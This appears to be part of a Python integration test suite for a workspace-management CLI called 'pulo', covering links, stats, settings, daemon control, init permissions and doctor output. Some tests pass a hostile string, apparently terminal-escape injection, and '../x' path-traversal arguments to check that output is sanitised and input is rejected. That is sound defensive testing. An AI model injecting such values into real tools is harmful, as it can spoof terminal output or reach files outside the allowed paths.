        assert "front no longer has BACK_URL" in out and [x["name"] for x in front["links"]] == ["API_URL"], out
        assert "has no link called NOPE" in c.run("disconnect", "front", "NOPE", code=1).stderr
        # A name is looked for in the project first, and must be one island.
        said = c.run("connect", "front", "nope", code=1).stderr
        assert "no island called nope" in said and "shop/prices (api)" in said and "notes/front (web)" in said, said
        fake.projects[3] = "blog"
        fake.add("prices", project=3)
        said = c.run("connect", "front", "prices", code=1).stderr
        assert "say shop/prices or blog/prices" in said, said
        near = fake.add("prices")
        c.run("connect", "front", "prices", "--json")
        assert posted(fake, "/links")[-1]["to"] == near["id"]
        assert "pulo disconnect NAME VAR" in c.run("disconnect", "front", "../x", code=2).stderr
        # Names in answers can hold anything.
        api.update(name="prices", links=[])
        front["links"] = [{"name": HOSTILE, "to": 2, "island": HOSTILE, "app": HOSTILE, "url": HOSTILE, "status": HOSTILE}]
        fake.notes = [HOSTILE]
        for args in (("show", "front"), ("connect", "front", "shop/prices"), ("rm", "prices", "--yes")):
            done = c.run(*args)
            no_controls(done.stdout + done.stderr)
            assert "owned" not in done.stdout, repr(done.stdout)
        fake.projects[2] = HOSTILE
        done = c.run("connect", "front", "nope", code=1)
        no_controls(done.stderr)


def busy():
    """agent-1 keeps two cores going, one in its VM and one in its app; agent-2 is stopped."""
    ms = int(time.monotonic() * 1000)
    parts = [{"name": "db", "kind": "service", "cpu_ms": ms, "memory": 91226112, "memory_limit": 536870912},
             {"name": "cache", "kind": "service", "cpu_ms": -1, "memory": -1, "memory_limit": 536870912},
             {"name": "web", "kind": "app", "cpu_ms": ms, "memory": 82837504, "memory_limit": 0}]
    vm = {"cpus": 2, "memory": 612368384, "memory_limit": 2147483648}
    return {"at_ms": ms, "mac": {"cpus": 12, "memory": 25769803776}, "limit": {"memory": 12884901888, "reserved": 2147483648},
            "workspaces": [{"id": 1, "cpu_ms": 2 * ms, "memory": 734003200, "vm": vm, "parts": parts},
                           {"id": 2, "cpu_ms": 0, "memory": 0, "parts": []}]}


def stats():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        fake.add("agent-2", status="stopped")
        fake.stats = busy
        lines = c.run("stats", cwd="/").stdout.splitlines()
        cells = [line.split() for line in lines]
        assert cells[1] == ["agent-1", "total", "200%", "700", "MB"], lines
        assert cells[2] == ["VM", "100%", "584", "MB", "2.0", "GB,", "2", "cores"], lines
        assert cells[3] == ["db", "100%", "87", "MB", "512", "MB"] and cells[4] == ["cache", "-", "?", "512", "MB"], lines
        assert cells[5] == ["web", "(app)", "100%", "79", "MB", "none"], lines
        assert cells[6] == ["agent-2", "not", "running", "-", "-", "-"], lines
        assert "2.0 GB of the 12.0 GB" in "\n".join(lines)
        one = json.loads(c.run("stats", "agent-2", "--json").stdout)
        assert [w["id"] for w in one["workspaces"]] == [2] and one["limit"]["memory"] == 12884901888, one
        assert "no island called nope" in c.run("stats", "nope", code=1).stderr


def settings():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        rows = [line.split() for line in c.run("settings", cwd="/").stdout.splitlines()]
        assert rows[1][:5] == ["memory", "12.0", "GB", "12.0", "GB"] and rows[4][:3] == ["idle", "10m", "10m"], rows
        out = c.run("settings", "set", "memory", "1g").stdout
        assert "This applies from the next start." in out and "left alone: agent-1." in out, out
        for args, sent in ((("cpus", "4"), {"cpus": 4}), (("keep-free", "10g"), {"keep_free_mb": 10240}), (("idle", "never"), {"idle_minutes": 0}),
                           (("ci-mac-memory", "8g"), {"ci_mac_memory_mb": 8192})):
            c.run("settings", "set", *args)
            assert fake.requests[-1] == ("PUT", "/v1/settings", sent), fake.requests[-1]
        assert "never" in c.run("settings").stdout and json.loads(c.run("settings", "--json").stdout)["memory_mb"] == 1024
        assert "from 1024 to 24576" in c.run("settings", "set", "memory", "64m", code=2).stderr
        assert "isn't a value for idle" in c.run("settings", "set", "idle", "soon", code=2).stderr


def hostile():
    c = Case()
    with c.fake() as fake:
        fake.name = "notes" + HOSTILE
        fake.add("agent-1", status="ready" + HOSTILE, branch="pulo/" + HOSTILE, error=HOSTILE)
        fake.detail, fake.notes, fake.step_seconds = HOSTILE, [HOSTILE], 0.05
        fake.ports = [{"port": 1, "address": "*", "pid": 2, "program": HOSTILE, "workspace": HOSTILE, "managed": False, "project": HOSTILE}]
        for args in (("ls",), ("show", "agent-1"), ("ports",), ("reset", "agent-1"), ("ls", "--json"), ("ports", "--json")):
            done = c.run(*args)
            no_controls(done.stdout + done.stderr)
            assert "owned" not in done.stdout or "--json" in args, repr(done.stdout)
        fake.fail = ("disk", "internal", "bad " + HOSTILE, HOSTILE)
        done = c.run("reset", "agent-1", code=1)
        no_controls(done.stdout + done.stderr)


def vanishing():
    c = Case()
    with c.fake() as fake:
        fake.add("agent-1")
        fake.step_seconds, fake.vanish_after = 30, 3
        began = time.time()
        said = c.run("reset", "agent-1", code=1).stderr
        assert "Lost the daemon while working on agent-1" in said and "pulo show agent-1" in said, said
        assert 5 < time.time() - began < 10


def daemon():
    c = Case()
    assert "isn't running" in c.run("daemon", "status", code=1).stdout
    assert "isn't running" in c.run("daemon", "stop").stdout
    fake = subprocess.Popen([sys.executable, os.path.join(ROOT, "tests", "fake_daemon.py"), c.home + "/pulo.sock"],
                            stdout=subprocess.PIPE)
    try:
        assert fake.stdout.readline() == b"listening\n"
        assert json.loads(c.run("daemon", "status", "--json").stdout) == {"running": True, "version": "0.1.0", "pid": fake.pid}
        assert "pid %d" % fake.pid in c.run("daemon", "start").stdout
        stopper = subprocess.Popen([PULO, "daemon", "stop"], env=c.env, stdout=subprocess.PIPE, text=True)
        assert fake.wait(timeout=5) == -signal.SIGTERM
        # The pretend daemon leaves its socket file; a connection to it is refused.
        assert "Islands keep running" in stopper.communicate(timeout=10)[0]
    finally:
        fake.kill()
    long = dict(c.env, PULO_HOME="/tmp/" + "x" * 120)
    done = subprocess.run([PULO, "daemon", "status"], env=long, capture_output=True, text=True, timeout=10)
    assert done.returncode == 1 and "shorter folder" in done.stderr, done.stderr


def usage():
    c = Case()
    for args in (("new",), ("rm",), ("ls", "-x"), ("daemon",), ("logs", "a", "../x"), ("new", "a", "--from")):
        assert c.run(*args, code=2).stderr.startswith("error: "), args
    assert "pulo new NAME" in c.run().stdout


def init_private():
    c = Case()
    path = c.root + "/.mcp.json"
    with open(path, "w") as f:
        f.write('{"mcpServers": {"x": {"env": {"KEY": "secret"}}}}')
    os.chmod(path, 0o600)
    c.run("init", "--yes")
    assert os.stat(path).st_mode & 0o777 == 0o600, "a file with keys became readable by others"
    with open(path) as f:
        assert json.load(f)["mcpServers"]["x"]["env"]["KEY"] == "secret"
    assert os.stat(c.root + "/pulo.yaml").st_mode & 0o777 == 0o644
    assert not [f for f in os.listdir(c.root) if "pulo-new" in f]


def init_meanwhile():
    """Someone edits a file while the question is open: their edit stays."""
    c = Case()
    path = c.root + "/AGENTS.md"
    main, side = pty.openpty()
    proc = subprocess.Popen([PULO, "init"], env=c.env, cwd=c.root, stdin=side, stdout=side, stderr=side)
    os.close(side)
    out = b""
    while b"[y/N]" not in out:
        out += os.read(main, 4096)
    with open(path, "w") as f:
        f.write("mine\n")
    os.write(main, b"y\n")
    try:
        while part := os.read(main, 4096):
            out += part
    except OSError:
        pass
    os.close(main)
    assert proc.wait(timeout=5) == 0 and b"in the meantime" in out, out
    with open(path) as f:
        assert f.read() == "mine\n"
    with open(c.root + "/.mcp.json") as f:
        assert "pulo" in f.read()


def tools():
    c = Case()
    with c.fake() as fake:
        said = c.run("tools").stdout
        assert "node" in said and "18.19.0" in said and "PostgreSQL 18" in said and "shop/fix-cart" in said, said
        assert "OrbStack: 1 of 1 containers running, 3 images" in said and "mailbox" in said, said
        no_controls(said)
        assert json.loads(c.run("tools", "--json").stdout)["managers"][0]["name"] == "Homebrew"
        assert "pulo tools [--json]" in c.run("tools", "--fix", code=2).stderr
        assert "--json" in c.run("doctor", "--fix", "--json", code=2).stderr


def doctor():
    c = Case()
    with c.fake() as fake:
        done = c.run("doctor", code=1)
        said = done.stdout
        assert "pnpm 10 is missing (packageManager in package.json)\n  brew install pnpm\n" in said, (said, done.stderr, fake.requests)
        assert "node >=24 is needed, and 22.1.0 is here" in said and "install it yourself" in said, said
        shown = json.loads(c.run("doctor", "--json", code=1).stdout)
        assert shown["project"] == "notes" and [m["tool"] for m in shown["missing"]] == ["pnpm", "node"], shown
        # Without a terminal nothing is asked or installed.
        assert "no terminal" in c.run("doctor", "--fix", code=4).stderr
        assert not posted(fake, "/v1/tools/install")
        c.terminal("doctor", "--fix", say="n", code=1)
        assert not posted(fake, "/v1/tools/install")
        out = c.terminal("doctor", "--fix", say="y", code=1)
        assert "Run 'brew install pnpm'?" in out and "==> Fetching pnpm" in out and "pnpm: done" in out, out
        assert posted(fake, "/v1/tools/install") == [{"tool": "pnpm", "project": "notes"}]
        fake.tools["missing"] = []
        assert "notes has what it needs." in c.run("doctor").stdout
        fake.trusted = False
        assert "pulo trust" in c.run("doctor", code=1).stderr


CASES = [tools, doctor, init_private, init_meanwhile, init, connect, connect_keeps, connect_formats, refuse, links, ask, on_path, symlinked_program, json_connect,
         trust, new, failing, reading, changing, logs, run, stats, settings, hostile, vanishing, daemon, usage, islands, ci, k8s, db]


def cleanup():
    for home in homes:
        shutil.rmtree(home, ignore_errors=True)


def give_up(*_):
    print("FAIL  stopped: out of time or interrupted", flush=True)
    cleanup()
    os._exit(1)


def main():
    if not os.path.exists(PULO):
        sys.exit("%s is missing; run tools/build.sh first" % PULO)
    for sig in (signal.SIGALRM, signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        signal.signal(sig, give_up)
    signal.alarm(45)
    cases = [c for c in CASES if not sys.argv[1:] or c.__name__ in sys.argv[1:]]
    failed = []
    lock = threading.Lock()
    began = time.time()

    def one(case):
        start = time.time()
        try:
            case()
            line = "ok    %s" % case.__name__
        except Exception as e:  # every failure is reported, and the others carry on
            failed.append(case.__name__)
            steps = traceback.extract_tb(e.__traceback__)
            line = "FAIL  %s at line %d (%s): %s" % (case.__name__, steps[1].lineno, steps[1].line, e)
        with lock:
            print("%s (%.1f s)" % (line, time.time() - start), flush=True)

    try:
        threads = [threading.Thread(target=one, args=(c,), daemon=True) for c in cases]
        for t in threads:
            t.start()
        for t in threads:
            t.join()
    finally:
        cleanup()
    print("%d of %d passed in %.1f s" % (len(cases) - len(failed), len(cases), time.time() - began))
    sys.exit(1 if failed else 0)


main()
